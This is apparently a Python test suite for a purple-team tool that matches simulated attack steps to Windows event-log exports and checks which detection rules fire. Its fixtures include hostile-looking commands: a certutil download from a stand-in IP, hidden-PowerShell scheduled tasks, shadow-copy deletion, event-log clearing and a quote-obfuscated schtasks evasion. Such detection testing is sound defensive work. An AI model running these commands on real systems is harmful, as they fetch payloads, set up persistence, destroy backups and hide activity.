"""A run of one's own (tools/ownrun.py, `rasd evidence --steps`): steps bound to an export, the rules that fire, what was expected."""
import hashlib
import json
import subprocess
import sys
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))

import ownrun  # noqa: E402

BOARD = ROOT / "purple" / "evasion_board" / "azure-20261209-quoted"
ENCODED = ROOT / "purple" / "evasion_board" / "azure-20261210-encoded"
POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
SCHTASKS = "T1053.005_schtasks_suspicious_creation"
SHADOW = f"{SCHTASKS}.quote_inside_switch_or_action"
T0 = datetime(2026, 12, 9, 15, 0, 0)
MINE = r"""title: Certutil Fetches A File
id: 5d2f0a53-7f0b-4a8e-9a55-0d6c1f2f8a11
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith: '\certutil.exe'
  selection_cli:
    CommandLine|contains: '-urlcache'
  condition: selection_img and selection_cli
level: medium
"""


def iso(t: datetime) -> str:
    return t.strftime("%Y-%m-%dT%H:%M:%S.000Z")


def process(t: datetime, command: str, image: str = "C:\\Windows\\System32\\schtasks.exe", host: str = "FS01.lab.local", **more) -> dict:
    return {"TimeCreated": iso(t), "Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": 1, "Computer": host, "Image": image,
            "OriginalFileName": image.rsplit("\\", 1)[-1], "CommandLine": command, "User": "LAB\\tester",
            "ParentImage": "C:\\Windows\\System32\\cmd.exe", **more}


def board_export() -> list[dict]:
    steps = json.loads((BOARD / "board.json").read_text(encoding="utf-8-sig"))
    rows = []
    for s in steps:
        rows.append(process(datetime.strptime(s["start_utc"][:19], "%Y-%m-%dT%H:%M:%S"), s["command_line"]))
        rows.append(process(datetime.strptime(s["end_utc"][:19], "%Y-%m-%dT%H:%M:%S"),
                            f'"C:\\Windows\\System32\\schtasks.exe" /delete /tn {s["marker"]}_x /f'))
    return rows


def judged(steps: list[dict], events: list[dict], rules: list[dict] | None = None, **more) -> dict:
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "steps.json"
        path.write_text(json.dumps(steps), encoding="utf-8")
        read = ownrun.read_steps(path)
    doc = ownrun.assess(read, events, [*ownrun.library_rules(), *(rules or [])], **more)
    return {r["id"]: r for r in doc["steps"]} | {"_doc": doc}


class TheBoardAsARun(unittest.TestCase):
    """The kept board, read from an export of its records, gives the verdicts the lab's Splunk gave."""

    @classmethod
    def setUpClass(cls):
        cls.doc = ownrun.assess(ownrun.read_steps(BOARD / "board.json"), board_export(), ownrun.library_rules())
        cls.kept = {s["id"]: s for s in json.loads((BOARD / "result.json").read_text(encoding="utf-8"))["steps"]}

    def test_every_step_is_bound_to_its_own_record_and_comes_out_as_on_the_board(self):
        self.assertEqual(self.doc["counts"]["as expected"], 6)
        for row in self.doc["steps"]:
            kept = self.kept[row["id"]]
            fired = {f["key"] for f in row["fired"]}
            self.assertEqual(row["records"], 1, "the run's marker is on every step and binds none of them")
            self.assertEqual(SCHTASKS in fired, kept["rule_fired"], row["id"])
            self.assertEqual(SHADOW in fired, kept["shadows"]["quote_inside_switch_or_action"], row["id"])

    def test_a_step_names_what_it_expects_by_its_kind(self):
        steps = {s["id"]: s for s in ownrun.read_steps(BOARD / "board.json")}
        self.assertEqual(steps["schtasks.quoted_whole"]["expect"], [SCHTASKS])
        self.assertEqual((steps["schtasks.quote_in_switch"]["expect"], steps["schtasks.quote_in_switch"]["quiet"]), ([SHADOW], [SCHTASKS]))
        twin = steps["schtasks.quoted_benign"]
        self.assertEqual((twin["family"], twin["nothing"], twin["expect"], twin["quiet"]), (SCHTASKS, False, [], []))
        self.assertEqual(twin["markers"], [])

    def test_a_record_that_fires_is_counted_as_a_canary_s_when_it_carries_a_token(self):
        row = next(r for r in self.doc["steps"] if r["id"] == "schtasks.quoted_whole")
        self.assertEqual(row["fired"][0]["canary"], 1)


class AHarmlessTwinOnTheBoard(unittest.TestCase):
    """A board's harmless twin answers for its own rule and that rule's shadows. Another rule may still read it: an
    encoded command with harmless text is still an encoded command."""

    ENCODED_RULE = "T1059.001_powershell_encoded_command"

    @classmethod
    def setUpClass(cls):
        cls.steps = json.loads((ENCODED / "board.json").read_text(encoding="utf-8-sig"))
        cls.export = [process(datetime.strptime(s["start_utc"][:19], "%Y-%m-%dT%H:%M:%S"), s["command_line"], image=POWERSHELL)
                      for s in cls.steps]
        cls.doc = ownrun.assess(ownrun.read_steps(ENCODED / "board.json"), cls.export, ownrun.library_rules())
        cls.rows = {r["id"]: r for r in cls.doc["steps"]}

    def test_the_encoded_board_comes_out_whole(self):
        self.assertEqual((self.doc["counts"]["as expected"], self.doc["counts"]["not as expected"]), (20, 0))

    def test_a_twin_read_by_another_rule_is_as_expected(self):
        for ident, family in (("logclear.encoded_benign", "T1685.005_event_log_clearing"),
                              ("pstask.encoded_benign", "T1053.005_powershell_scheduled_task_creation")):
            row = self.rows[ident]
            self.assertEqual({f["key"] for f in row["fired"]}, {self.ENCODED_RULE}, ident)
            self.assertEqual((row["verdict"], row["expect_nothing"], row["fired_unexpectedly"]), ("as expected", False, []), ident)
            self.assertIn(family, row["quiet"])
            self.assertIn(f"{family}.name_inside_encoded_command", row["quiet"])
            self.assertTrue(all(q == family or q.startswith(family + ".") for q in row["quiet"]), row["quiet"])

    def test_a_twin_its_own_family_reads_is_not_as_expected(self):
        evasive = next(s for s in self.steps if s["id"] == "logclear.encoded")
        twin = dict(next(s for s in self.steps if s["id"] == "logclear.encoded_benign"), command_line=evasive["command_line"],
                    start_utc=evasive["start_utc"], end_utc=evasive["end_utc"])
        row = judged([twin], self.export)["logclear.encoded_benign"]
        self.assertEqual(row["verdict"], "not as expected")
        self.assertEqual(row["fired_unexpectedly"], ["T1685.005_event_log_clearing.name_inside_encoded_command"])

    def test_a_twin_of_a_rule_nobody_has_is_not_judged(self):
        twin = dict(next(s for s in self.steps if s["id"] == "logclear.encoded_benign"), rule="T0000_no_such_rule")
        row = judged([twin], self.export)["logclear.encoded_benign"]
        self.assertEqual((row["verdict"], row["unknown_rules"]), ("not judged", ["T0000_no_such_rule"]))


class OwnSteps(unittest.TestCase):
    def setUp(self):
        self.fetch = 'certutil.exe -urlcache -split -f http://203.0.113.7/a.txt C:\\Users\\Public\\a.txt'
        self.events = [process(T0 + timedelta(seconds=3), self.fetch, "C:\\Windows\\System32\\certutil.exe"),
                       process(T0 + timedelta(minutes=5, seconds=2), "certutil.exe -hashfile C:\\Windows\\notepad.exe", "C:\\Windows\\System32\\certutil.exe"),
                       process(T0 + timedelta(minutes=9), 'schtasks /create /tn Upd /tr "powershell -w hidden -f C:\\ProgramData\\u.ps1" /sc onlogon'),
                       process(T0 + timedelta(minutes=20), "whoami /all", "C:\\Windows\\System32\\whoami.exe", host="WS02.lab.local")]
        import yaml
        self.mine = [{"key": "certutil_fetch", "kind": "yours", "title": "Certutil Fetches A File", "rule": yaml.safe_load(MINE),
                      "names": {"certutil_fetch", "certutil_fetch.yml", "certutil fetches a file", "5d2f0a53-7f0b-4a8e-9a55-0d6c1f2f8a11"}}]

    def step(self, **over) -> dict:
        return {"id": "fetch", "host": "FS01", "start": iso(T0), "command_line": self.fetch, **over}

    def test_a_rule_of_one_s_own_is_named_by_its_title_its_id_or_its_file(self):
        for name in ("Certutil Fetches A File", "certutil_fetch", "certutil_fetch.yml", "5D2F0A53-7f0b-4a8e-9a55-0d6c1f2f8a11"):
            row = judged([self.step(expect=[name])], self.events, self.mine)["fetch"]
            self.assertEqual((row["verdict"], [f["key"] for f in row["fired"]]), ("as expected", ["certutil_fetch"]), name)
            self.assertEqual(row["fired"][0]["kind"], "yours")

    def test_a_rule_that_was_expected_and_stayed_quiet_says_which_selection_did_not_match(self):
        row = judged([self.step(id="hash", start=iso(T0 + timedelta(minutes=5)), command_line="certutil.exe -hashfile C:\\Windows\\notepad.exe",
                                expect="certutil_fetch")], self.events, self.mine)["hash"]
        self.assertEqual(row["verdict"], "not as expected")
        self.assertEqual(row["missed"], [{"rule": "certutil_fetch", "why": "its record was read and the rule did not match: selection_cli"}])

    def test_a_command_line_with_a_percent_sign_binds_to_the_record_each_sensor_wrote(self):
        """Sysmon writes each percent sign of a command line twice and Security 4688 writes it once (tools/sensor.py):
        both records are the step's, and a rule that looks for the variable anywhere fires on both."""
        typed = 'schtasks /create /tn Upd2 /tr "%TEMP%\\upd.exe" /sc onlogon'
        at = T0 + timedelta(minutes=30)
        sysmon = process(at, typed.replace("%", "%%"))
        security = {"TimeCreated": iso(at), "Channel": "Security", "EventID": 4688, "Computer": "FS01.lab.local", "CommandLine": typed,
                    "NewProcessName": "C:\\Windows\\System32\\schtasks.exe", "SubjectUserName": "tester"}
        step = self.step(id="task", start=iso(at), command_line=typed, expect=SCHTASKS)
        both = judged([step], [*self.events, sysmon, security], self.mine)["task"]
        self.assertEqual((both["records"], both["verdict"]), (2, "as expected"))
        alone = judged([step], [*self.events, sysmon], self.mine)["task"]
        self.assertEqual((alone["records"], alone["verdict"]), (1, "as expected"))
        self.assertEqual(judged([step], [*self.events, process(at, typed.replace("%TEMP%", "%%TEMP%"))], self.mine)["task"]["records"], 0,
                         "a record that is not the command line with each sign twice is another command")
        self.assertEqual(judged([step], [*self.events, {**security, "CommandLine": typed.replace("%", "%%")}], self.mine)["task"]["records"], 0,
                         "Security 4688 writes the sign once: one with it twice is another command")

    def test_a_rule_that_needs_what_follows_the_sign_is_told_what_sysmon_wrote(self):
        import yaml
        strict = {"key": "task_from_temp", "kind": "yours", "title": "Task From The Temp Folder", "names": {"task_from_temp"},
                  "rule": yaml.safe_load("title: Task From The Temp Folder\nlogsource: {product: windows, category: process_creation}\n"
                                         "detection:\n  selection:\n    CommandLine|contains: '%TEMP%\\upd'\n  condition: selection\n")}
        typed = 'schtasks /create /tn Upd2 /tr "%TEMP%\\upd.exe" /sc onlogon'
        at = T0 + timedelta(minutes=30)
        step = self.step(id="task", start=iso(at), command_line=typed, expect="task_from_temp")
        row = judged([step], [*self.events, process(at, typed.replace("%", "%%"))], [strict])["task"]
        self.assertEqual((row["records"], row["verdict"]), (1, "not as expected"))
        self.assertEqual(row["missed"], [{"rule": "task_from_temp", "why": "Sysmon wrote each percent sign of the command line twice, and the rule "
                                          "matches the command line as the process received it, not as this record holds it"}])
        as_typed = judged([step], [*self.events, process(at, typed)], [strict])["task"]
        self.assertEqual(as_typed["verdict"], "as expected", "a record that holds the command line as typed fires the rule")

    def test_a_record_the_siem_left_with_xml_entities_is_the_step_s_and_a_rule_is_told_what_the_record_holds(self):
        """A field a SIEM read out of the event XML by a pattern holds &amp; for &: the lab's export does for the command
        line of Security 4688 and for Sysmon's ParentCommandLine."""
        import yaml
        typed = '"C:\\Windows\\System32\\cmd.exe" /c "echo x 50%done >NUL & hostname.exe"'
        at = T0 + timedelta(minutes=40)
        security = {"TimeCreated": iso(at), "Channel": "Security", "EventID": 4688, "Computer": "FS01.lab.local",
                    "NewProcessName": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\cmd.exe",
                    "CommandLine": typed.replace("&", "&amp;").replace(">", "&gt;")}
        sysmon = process(at, typed.replace("%", "%%"), "C:\\Windows\\System32\\cmd.exe")
        chained = {"key": "cmd_chain", "kind": "yours", "title": "Cmd Chains A Second Program", "names": {"cmd_chain"},
                   "rule": yaml.safe_load("title: Cmd Chains A Second Program\nlogsource: {product: windows, category: process_creation}\n"
                                          "detection:\n  selection:\n    CommandLine|contains: '>NUL & '\n  condition: selection\n")}
        step = self.step(id="chain", start=iso(at), command_line=typed, expect="cmd_chain")
        both = judged([step], [*self.events, security, sysmon], [chained])["chain"]
        self.assertEqual((both["records"], both["verdict"]), (2, "as expected"), "Sysmon's record holds the characters as they are")
        alone = judged([step], [*self.events, security], [chained])["chain"]
        self.assertEqual((alone["records"], alone["verdict"]), (1, "not as expected"))
        self.assertEqual(alone["missed"][0]["why"], "the export holds CommandLine with XML entities (&amp; for &), and the rule matches the "
                         "value Windows logged, not the text this record holds")

    def audited(self, t: datetime, command: str, image: str = "C:\\Windows\\System32\\vssadmin.exe") -> dict:
        """The Security log's record of a process start (4688), as an export without a profile holds it."""
        return {"TimeCreated": iso(t), "Channel": "Security", "EventID": 4688, "Computer": "FS01.lab.local", "NewProcessName": image,
                "CommandLine": command, "ParentProcessName": "C:\\Windows\\System32\\cmd.exe", "SubjectUserName": "itadmin",
                "SubjectDomainName": "FS01"}

    def test_a_step_only_the_security_log_kept_is_read_in_its_own_field_names_and_says_so(self):
        import profiles
        rule = "T1490_shadow_copy_deletion"
        step = {"id": "copies", "host": "FS01", "start": iso(T0), "marker": "delete shadows", "expect": rule}
        kept = [self.audited(T0 + timedelta(seconds=2), "vssadmin.exe  delete shadows /all /quiet")]
        as_exported = judged([step], kept)["copies"]
        self.assertEqual(as_exported["verdict"], "not as expected")
        why = as_exported["missed"][0]["why"]
        self.assertIn("in the Security log holds other field names than the rule reads", why)
        self.assertIn("--profile windows-security-4688", why)
        read, _ = profiles.apply(kept, "windows-security-4688")
        row = judged([step], read)["copies"]
        self.assertEqual((row["verdict"], [(f["key"], f["read_in"]) for f in row["fired"]]), ("as expected", [(rule, "Security")]))
        self.assertEqual(row["logs"], ["Security"])
        self.assertIn(f"{rule} (read in the Security log)", ownrun.fired_text(row))

    def test_a_step_its_own_sensor_kept_too_names_no_other_log(self):
        import profiles
        rule = "T1490_shadow_copy_deletion"
        command, image = "vssadmin.exe  delete shadows /all /quiet", "C:\\Windows\\System32\\vssadmin.exe"
        both, _ = profiles.apply([process(T0, command, image), self.audited(T0, command)], "windows-security-4688")
        row = judged([{"id": "copies", "host": "FS01", "start": iso(T0), "marker": "delete shadows", "expect": rule}], both)["copies"]
        self.assertEqual([(f["key"], f["records"], f["read_in"]) for f in row["fired"]], [(rule, 2, None)])
        self.assertEqual(row["logs"], ["Security", "Sysmon"])
        self.assertNotIn("read in the", ownrun.fired_text(row))

    def test_a_record_no_profile_makes_the_rule_match_keeps_its_first_reason(self):
        listing = [self.audited(T0, "vssadmin.exe  list shadows")]
        row = judged([{"id": "copies", "host": "FS01", "start": iso(T0), "marker": "list shadows", "expect": "T1490_shadow_copy_deletion"}], listing)["copies"]
        self.assertIn("the rule did not match", row["missed"][0]["why"])

    def test_a_step_with_no_record_says_whether_the_host_wrote_anything_then(self):
        row = judged([self.step(id="gone", command_line="certutil.exe -decode a b", expect="certutil_fetch")], self.events, self.mine)["gone"]
        self.assertEqual((row["records"], row["missed"][0]["why"]), (0, "no record of the step is in the export"))
        self.assertIn("1 record(s) of fs01 are in its time and none carries its command line or marker", row["seen"])
        row = judged([self.step(id="dark", host="DC09", expect="certutil_fetch")], self.events, self.mine)["dark"]
        self.assertEqual(row["seen"], "no record of dc09 in its time is in the export")

    def test_a_library_rule_and_its_reason_when_the_step_s_records_are_of_another_log(self):
        row = judged([self.step(expect=["T1685.005_security_log_cleared", "certutil_fetch"])], self.events, self.mine)["fetch"]
        self.assertEqual([m["rule"] for m in row["missed"]], ["T1685.005_security_log_cleared"])
        self.assertEqual(row["missed"][0]["why"], "the step's records are of process_creation; the rule reads windows/security")

    def test_a_harmless_twin_expects_nothing_and_a_rule_named_quiet_must_stay_so(self):
        twin = self.step(id="twin", host="WS02", start=iso(T0 + timedelta(minutes=20)), command_line="whoami /all", expect="none")
        self.assertEqual(judged([twin], self.events, self.mine)["twin"]["verdict"], "as expected")
        loud = judged([self.step(expect="none")], self.events, self.mine)["fetch"]
        self.assertEqual((loud["verdict"], loud["fired_unexpectedly"]), ("not as expected", ["certutil_fetch"]))
        held = judged([self.step(quiet=["certutil_fetch"])], self.events, self.mine)["fetch"]
        self.assertEqual((held["verdict"], held["fired_unexpectedly"]), ("not as expected", ["certutil_fetch"]))

    def test_a_step_that_asks_for_nothing_is_told_what_fired(self):
        rows = judged([self.step(), self.step(id="task", start=iso(T0 + timedelta(minutes=9)), marker="/tn Upd", command_line=None),
                       self.step(id="idle", host="WS02", start=iso(T0 + timedelta(minutes=20)), command_line="whoami /all")], self.events, self.mine)
        self.assertEqual((rows["fetch"]["verdict"], rows["task"]["verdict"], rows["idle"]["verdict"]), ("fired", "fired", "quiet"))
        self.assertEqual([f["key"] for f in rows["task"]["fired"]], [SCHTASKS])

    def test_a_step_may_carry_more_than_one_marker(self):
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "steps.json"
            f.write_text(json.dumps([{"id": "clear", "host": "FS01", "start": iso(T0), "marker": ["cl System", "Eventlog, x"]}]), encoding="utf-8")
            step = ownrun.read_steps(f)[0]
        self.assertEqual(step["markers"], ["cl System", "Eventlog, x"])
        self.assertTrue(ownrun.belongs({"Provider_Name": "Microsoft-Windows-Eventlog, x"}, step))
        self.assertTrue(ownrun.belongs({"CommandLine": "wevtutil cl System"}, step))
        self.assertFalse(ownrun.belongs({"CommandLine": "wevtutil el"}, step))

    def test_a_step_with_neither_command_line_nor_marker_is_bound_by_time_alone_and_says_so(self):
        row = judged([{"id": "window", "host": "FS01", "start": iso(T0), "end": iso(T0 + timedelta(minutes=6))}], self.events, self.mine)["window"]
        self.assertEqual((row["bound_by"], row["records"]), ("time alone", 2))
        self.assertIn("bound by time alone", row["seen"])

    def test_a_rule_nobody_gave_is_not_judged(self):
        row = judged([self.step(expect="a rule that is nowhere")], self.events, self.mine)["fetch"]
        self.assertEqual((row["verdict"], row["unknown_rules"]), ("not judged", ["a rule that is nowhere"]))

    def test_the_siem_s_alert_is_tied_to_the_step_by_rule_host_and_time(self):
        alerts = [{"_time": iso(T0 + timedelta(minutes=6)), "search_name": "Corp - Certutil Fetches A File", "host": "FS01"},
                  {"_time": iso(T0 + timedelta(minutes=6)), "search_name": "Corp - Certutil Fetches A File", "host": "WS02"},
                  {"_time": iso(T0 + timedelta(hours=3)), "search_name": "Corp - Certutil Fetches A File", "host": "FS01"}]
        row = judged([self.step(expect="certutil_fetch")], self.events, self.mine, alerts=alerts)["fetch"]
        self.assertEqual(row["raised"], [{"rule": "certutil_fetch", "alert": "corp - certutil fetches a file",
                                          "at": "2026-12-09T15:06:00Z", "seconds": 360.0}])
        self.assertEqual(judged([self.step(expect="certutil_fetch")], self.events, self.mine, alerts=[])["fetch"]["raised"], [])


class TheFile(unittest.TestCase):
    def read(self, name: str, text: str) -> list[dict]:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / name
            path.write_text(text, encoding="utf-8")
            return ownrun.read_steps(path)

    def test_yaml_csv_json_lines_and_a_steps_key_are_read(self):
        yml = self.read("run.yml", "steps:\n  - id: one\n    host: [FS01.lab.local, DC01]\n    start: 2026-12-09T15:00:00Z\n    expect: none\n")
        self.assertEqual((yml[0]["hosts"], yml[0]["nothing"], (yml[0]["end"] - yml[0]["start"]).seconds), (["fs01", "dc01"], True, 60))
        rows = self.read("run.csv", "name,host,start_utc,end_utc,command,expect\none,FS01,2026-12-09T15:00:00Z,2026-12-09T15:00:05Z,whoami,a; b\n")
        self.assertEqual((rows[0]["id"], rows[0]["command_line"], rows[0]["expect"]), ("one", "whoami", ["a", "b"]))
        lines = self.read("run.jsonl", '{"id": "one", "host": "FS01", "start": "2026-12-09 15:00:00"}\n{"id": "two", "host": "FS01", "start": "2026-12-09 15:01:00"}\n')
        self.assertEqual([s["id"] for s in lines], ["one", "two"])

    def test_a_file_that_is_not_a_run_is_refused_with_the_reason(self):
        for name, text, why in (("a.json", "{}", "a run is a list of steps"), ("a.json", '[{"id": "x", "start": "2026-12-09T15:00:00Z"}]', "no host"),
                                ("a.json", '[{"id": "x", "host": "h", "start": "yesterday"}]', "is not a time"),
                                ("a.json", '[{"id": "x", "host": "h", "start": "2026-12-09T15:00:00Z", "end": "2026-12-09T14:00:00Z"}]', "ends before it starts"),
                                ("a.json", '[{"id": "x", "host": "h", "start": "2026-12-09T15:00:00Z"}, {"id": "x", "host": "h", "start": "2026-12-09T15:00:00Z"}]', "share one id"),
                                ("a.yml", "steps: [1, 2", "a.yml")):
            with self.assertRaises(ownrun.RunError) as caught:
                self.read(name, text)
            self.assertIn(why, str(caught.exception))


class CommandLine(unittest.TestCase):
    def run_it(self, *argv: str) -> subprocess.CompletedProcess:
        return subprocess.run([sys.executable, str(ROOT / "rasd.py"), "evidence", *argv], capture_output=True, text=True, encoding="utf-8")

    def test_the_board_read_from_an_export_and_a_rule_of_one_s_own_beside_it(self):
        with tempfile.TemporaryDirectory() as tmp:
            export, rule, out, data = (Path(tmp) / n for n in ("export.jsonl", "certutil_fetch.yml", "run.md", "run.json"))
            export.write_text("".join(json.dumps(e) + "\n" for e in board_export()), encoding="utf-8")
            rule.write_text(MINE, encoding="utf-8")
            done = self.run_it("--steps", str(BOARD / "board.json"), "--logs", str(export), "--rules", str(rule), "--out", str(out), "--json", str(data))
            self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
            self.assertIn("6 as expected", done.stdout)
            self.assertIn("1 of yours", done.stdout)
            doc = json.loads(data.read_text(encoding="utf-8"))
            self.assertEqual((doc["counts"]["as expected"], doc["rules"]["yours"]), (6, 1))
            page = out.read_text(encoding="utf-8")
            self.assertIn("| schtasks.quoted_benign | fs01 | 2026-12-09T15:43:13Z | 1 record(s) | nothing | as expected |", page)
            self.assertIn("## What this does not say", page)
            steps = Path(tmp) / "steps.yml"
            steps.write_text("- id: missed\n  host: FS01\n  start: 2026-12-09T15:41:57Z\n  command_line: nothing ran this\n  expect: certutil_fetch\n", encoding="utf-8")
            missed = self.run_it("--steps", str(steps), "--logs", str(export), "--rules", str(rule))
            self.assertEqual(missed.returncode, 1)
            self.assertIn("expected and quiet", missed.stdout)

    def test_inputs_that_do_not_add_up_are_refused(self):
        self.assertEqual(self.run_it("--steps", str(BOARD / "board.json")).returncode, 2)
        self.assertEqual(self.run_it("--steps", "no-such-file.yml", "--logs", str(BOARD / "board.json")).returncode, 2)
        self.assertEqual(self.run_it("--rules", "x.yml", "--check").returncode, 2)


class ARunKeptFromTheLab(unittest.TestCase):
    """purple/own_runs/azure-20261210-own-run: two steps run by hand on a lab host while the pilot ran, the records as the
    lab's SIEM held them, and three rules and a web path given as one's own. The kept records are read again here; what
    was read on the lab is in run.json."""
    FOLDER = ROOT / "purple" / "own_runs" / "azure-20261210-own-run"
    BY_HAND = "curl asks for the old configuration export, by hand"

    @classmethod
    def setUpClass(cls):
        held = tempfile.TemporaryDirectory()
        cls.addClassCleanup(held.cleanup)
        cls.out = Path(held.name)
        cls.export, cls.rules = str(cls.FOLDER / "export.jsonl"), str(cls.FOLDER / "rules")
        cls.codes = {}
        for name in ("a", "b"):
            cls.codes[name] = cls.rasd("evidence", "--steps", str(cls.FOLDER / f"run-{name}.yml"), "--logs", cls.export,
                                       "--rules", cls.rules, "--json", str(cls.out / f"{name}.json")).returncode

    @staticmethod
    def rasd(*argv: str) -> subprocess.CompletedProcess:
        return subprocess.run([sys.executable, str(ROOT / "rasd.py"), *argv], capture_output=True, text=True, encoding="utf-8")

    def read(self, name: str) -> dict:
        return json.loads((self.out / name).read_text(encoding="utf-8"))

    def test_the_records_kept_are_the_ones_the_run_names(self):
        run = json.loads((self.FOLDER / "run.json").read_text(encoding="utf-8"))
        raw = (self.FOLDER / "export.jsonl").read_bytes()
        self.assertEqual(hashlib.sha256(raw).hexdigest(), run["export"]["sha256"])
        self.assertEqual(len(raw.splitlines()), run["export"]["records"])
        self.assertEqual(sorted(p.name for p in (self.FOLDER / "rules").iterdir()), ["chain.yml", "fetch.yml", "percent.yml"])

    def test_a_rule_is_told_what_the_sensor_and_the_siem_made_of_its_record(self):
        first, second = self.read("a.json")["steps"]
        self.assertEqual(self.codes["a"], 1, "a step that did not come out as expected")
        self.assertEqual((first["verdict"], first["records"], first["fired"]), ("not as expected", 2, []))
        why = {m["rule"]: m["why"] for m in first["missed"]}
        self.assertIn("Sysmon wrote each percent sign of the command line twice", why["percent"])
        self.assertIn("the export holds ParentCommandLine with XML entities", why["chain"])
        self.assertEqual(second["verdict"], "as expected")
        self.assertEqual([(f["key"], f["kind"], f["records"], f["canary"]) for f in second["fired"]], [("fetch", "yours", 1, 1)])

    def test_the_run_tells_its_own_alert_from_a_case_to_read(self):
        step = self.read("b.json")["steps"][0]
        self.assertEqual((self.codes["b"], step["id"], step["verdict"]), (0, self.BY_HAND, "as expected"))
        self.assertEqual([(f["key"], f["records"], f["canary"]) for f in step["fired"]], [("fetch", 1, 0)], "no canary made this record")
        self.assertEqual(self.rasd("adopt", self.export, "--rules", self.rules, "--json", str(self.out / "plain.json")).returncode, 0)
        self.assertEqual(self.rasd("adopt", self.export, "--rules", self.rules, "--witnessed", str(self.out / "b.json"),
                                   "--json", str(self.out / "with.json")).returncode, 0)
        plain = {d["detection"]: d for d in self.read("plain.json")["detections"] if d.get("yours")}
        told = {d["detection"]: d for d in self.read("with.json")["detections"] if d.get("yours")}
        self.assertEqual((plain["fetch"]["decision"], plain["fetch"]["alerts"]), ("deploy silent", 1))
        self.assertIn("1 alert in the export: read each one", plain["fetch"]["why"])
        self.assertEqual((told["fetch"]["decision"], told["fetch"]["alerts"], told["fetch"]["run_alerts"]), ("deploy", 0, 1))
        self.assertIn(f"it was seen to fire on the step '{self.BY_HAND}' of your own run", told["fetch"]["why"])
        for rule in ("chain", "percent"):
            self.assertEqual((plain[rule]["decision"], told[rule]["decision"]), ("fix first", "fix first"), rule)
            self.assertIn("are missed as the export holds them", told[rule]["why"])

    def test_the_scan_names_the_touch_of_a_decoy_of_one_s_own_and_takes_the_run(self):
        argv = ["scan", self.export, "--mine", "webpath:/ops/config-export-2019", "--rules", self.rules, "--only", "deceive,evidence", "--quiet"]
        self.assertEqual(self.rasd(*argv, "--json", str(self.out / "scan.json")).returncode, 0)
        self.assertEqual(self.rasd(*argv, "--witnessed", str(self.out / "b.json"), "--json", str(self.out / "scan-run.json")).returncode, 0)
        doc, with_run = self.read("scan.json"), self.read("scan-run.json")
        part = next(t for t in doc["techniques"] if t["technique"] == "deceive")
        decoy = part["result"]["yours"][0]
        self.assertEqual((decoy["kind"], decoy["state"]), ("webpath", "armed"))
        self.assertEqual(decoy["decoys"]["/ops/config-export-2019"],
                         {"touches": 1, "canary": 1, "first": "2026-12-10T19:28:57Z", "last": "2026-12-10T19:28:57Z",
                          "by": ["192.168.56.132 (recorded on lab-web01)"]})
        self.assertIn("yours: 1 decoy of 1 kind · 1 armed · 1 touched · 1 seen to fire on a canary's touch", part["headline"])
        self.assertIn("your webpath decoy /ops/config-export-2019 was touched 1 time (2026-12-10T19:28:57Z, by 192.168.56.132 "
                      "(recorded on lab-web01)): nothing legitimate touches a decoy", part["findings"])
        rows = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        self.assertEqual({k: v["decision"] for k, v in rows.items()},
                         {"decoys.webpath": "deploy silent", "decoys.webpath.shadow": "deploy silent", "fetch": "deploy silent",
                          "chain": "fix first", "percent": "fix first"})
        self.assertEqual(rows["decoys.webpath"]["says"]["deceive"], "1 decoy of yours, armed, touched 1 time, 1 seen to fire on a canary's touch")
        after = {r["detection"]: r for r in with_run["decisions"] if r.get("yours")}
        self.assertEqual(after["fetch"]["decision"], "deploy", "given the run, the alert is the run's own")
        self.assertEqual(after["decoys.webpath"]["decision"], "deploy silent", "the touch of the decoy is no step of the run's rules")


class WhatOneAnswerGivesTheNext(unittest.TestCase):
    """samples/own: a rule, decoys and a run of one's own; what two entries write is what the third reads."""
    OWN = ROOT / "samples" / "own"

    def rasd(self, *argv: str) -> subprocess.CompletedProcess:
        return subprocess.run([sys.executable, str(ROOT / "rasd.py"), *argv], capture_output=True, text=True, encoding="utf-8", cwd=ROOT)

    def test_the_sample_run_reads_as_expected_against_the_library_and_the_sample_rule(self):
        done = self.rasd("evidence", "--steps", str(self.OWN / "run.yml"), "--logs", str(self.OWN / "run-export.jsonl"),
                         "--rules", str(self.OWN / "schtasks_cmd.yml"))
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertIn("3 as expected · 0 not as expected", done.stdout)
        self.assertIn("quote_inside_switch_or_action (shadow)", done.stdout)

    def test_shadows_and_decoy_rules_written_by_their_entries_are_read_against_the_same_run(self):
        with tempfile.TemporaryDirectory() as tmp:
            shadows, decoys, steps = Path(tmp) / "shadows", Path(tmp) / "decoys", Path(tmp) / "run.yml"
            export = str(self.OWN / "run-export.jsonl")
            made = self.rasd("shadow", str(self.OWN / "schtasks_cmd.yml"), "--export", export, "--out", str(shadows))
            self.assertEqual(made.returncode, 0, made.stdout + made.stderr)
            self.assertIn("in your export: 1 hit(s)", made.stdout)
            planted = self.rasd("deceive", "--mine", str(self.OWN / "decoys.yml"), "--export", export, "--out", str(decoys))
            self.assertEqual(planted.returncode, 0, planted.stdout + planted.stderr)
            self.assertIn("5 of 5 rules proven · 1 decoy(s) touched in your export", planted.stdout)
            steps.write_text(yaml.safe_dump({"steps": [
                {"id": "quoted switch", "host": "WS07.corp.example", "start": "2026-12-09T10:05:00Z",
                 "command_line": 'schtasks /cr"eate" /tn Updater2 /tr "cmd.exe /c C:\\ProgramData\\u.cmd" /sc onlogon',
                 "expect": "schtasks_cmd.quotes_inside_words", "quiet": "schtasks_cmd"},
                {"id": "decoy logon", "host": "DC01.corp.example", "start": "2026-12-09T10:15:00Z", "marker": "svc_old_backup",
                 "expect": "decoys.account"}]}), encoding="utf-8")
            done = self.rasd("evidence", "--steps", str(steps), "--logs", export, "--rules", str(self.OWN / "schtasks_cmd.yml"),
                             str(shadows), str(decoys))
            self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
            self.assertIn("2 as expected · 0 not as expected", done.stdout)
            self.assertIn("schtasks_cmd.quotes_inside_words (yours)", done.stdout)
